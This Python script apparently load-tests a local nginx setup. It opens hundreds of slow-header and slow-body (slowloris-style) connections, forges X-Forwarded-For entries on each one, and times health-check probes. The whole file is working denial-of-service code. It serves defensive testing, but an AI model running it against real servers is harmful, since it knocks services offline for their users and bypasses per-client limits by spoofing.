#!/usr/bin/env python3
"""Slow-connection attacks against nginx, while watching that normal requests stay fast.
   usage: slowloris.py <port> <origin-secret> <out.json>
 headers phase: 400 connections each send the start of a request and then trickle one header line every 2 s (never finishing)
 body phase:    200 connections send a complete header promising a body, then trickle the body one byte a second
 The body attacker is ONE visitor (the last X-Forwarded-For entry) who forges a different earlier entry on every
 connection. /api/health is probed as a DIFFERENT visitor throughout, and once as the attacker.
 Reports how many connections the server closed, and after how long, the status codes, and the probe timings."""
import collections, itertools, json, socket, sys, time

port, secret, out = int(sys.argv[1]), sys.argv[2], sys.argv[3]
result = {}


ATTACKER, OTHER = '203.0.113.66', '198.51.100.7'


def health_latency(visitor=OTHER):
    t = time.time()
    s = socket.create_connection(('127.0.0.1', port), timeout=10)
    s.sendall(f'GET /api/health HTTP/1.1\r\nHost: x\r\nX-Origin-Verify: {secret}\r\nX-Forwarded-For: {visitor}\r\nConnection: close\r\n\r\n'.encode())
    data = b''
    while True:
        c = s.recv(4096)
        if not c:
            break
        data += c
    s.close()
    return round((time.time() - t) * 1000), data.split(b' ', 2)[1].decode()


def phase(name, n, make_opening, trickle, max_s=40):
    closed_at = []
    socks = []
    for _ in range(n):
        try:
            s = socket.create_connection(('127.0.0.1', port), timeout=5)
            s.sendall(make_opening())
            s.setblocking(False)
            socks.append(s)
        except Exception:
            pass
    opened = len(socks)
    start = time.time()
    alive = list(socks)
    probes = []
    statuses = collections.Counter()
    as_attacker = None
    last_trickle = 0
    while alive and time.time() - start < max_s:
        now = time.time() - start
        if now - last_trickle >= (2 if name == 'headers' else 1):
            last_trickle = now
            for s in list(alive):
                try:
                    s.send(trickle())
                except Exception:
                    pass
        for s in list(alive):
            try:
                d = s.recv(4096)
                if d == b'' or b'HTTP/1.1' in d:     # the server closed it, or answered it (a 408 / 400 for the slow request)
                    closed_at.append(round(now, 1))
                    statuses[d.split(b' ', 2)[1].decode() if d else 'closed'] += 1
                    alive.remove(s)
                    s.close()
            except BlockingIOError:
                pass
            except Exception:
                closed_at.append(round(now, 1))
                alive.remove(s)
        if not probes or time.time() - probes[-1][0] > 2.5:
            try:
                ms, st = health_latency()
                probes.append((time.time(), ms, st))
                if name == 'body' and as_attacker is None and now > 3:
                    as_attacker = health_latency(ATTACKER)[1]
            except Exception as e:
                probes.append((time.time(), -1, type(e).__name__))
        time.sleep(0.2)
    for s in alive:
        s.close()
    result[name] = {
        'connections_opened': opened,
        'closed_by_server': len(closed_at),
        'still_open_at_end': len(alive),
        'answer_statuses': dict(statuses),
        'attacker_own_health_status': as_attacker,
        'first_closed_s': min(closed_at) if closed_at else None,
        'last_closed_s': max(closed_at) if closed_at else None,
        'health_probes_during': len(probes),
        'health_ms_median': sorted(p[1] for p in probes)[len(probes) // 2] if probes else None,
        'health_ms_max': max((p[1] for p in probes), default=None),
        'health_statuses': sorted({p[2] for p in probes}),
    }


phase('headers', 400,
      lambda: f'GET /api/health HTTP/1.1\r\nHost: x\r\nX-Origin-Verify: {secret}\r\nX-Slow: a\r\n'.encode(),
      lambda: b'X-Slow: b\r\n')
forged = itertools.count(1)
phase('body', 200,
      lambda: f'POST /api/query HTTP/1.1\r\nHost: x\r\nX-Origin-Verify: {secret}\r\nContent-Type: application/json\r\nContent-Length: 5000\r\nX-Forwarded-For: 10.0.{next(forged)}.1, {ATTACKER}\r\n\r\n'.encode(),
      lambda: b'x')
json.dump(result, open(out, 'w'), indent=1)
print(json.dumps(result, indent=1))
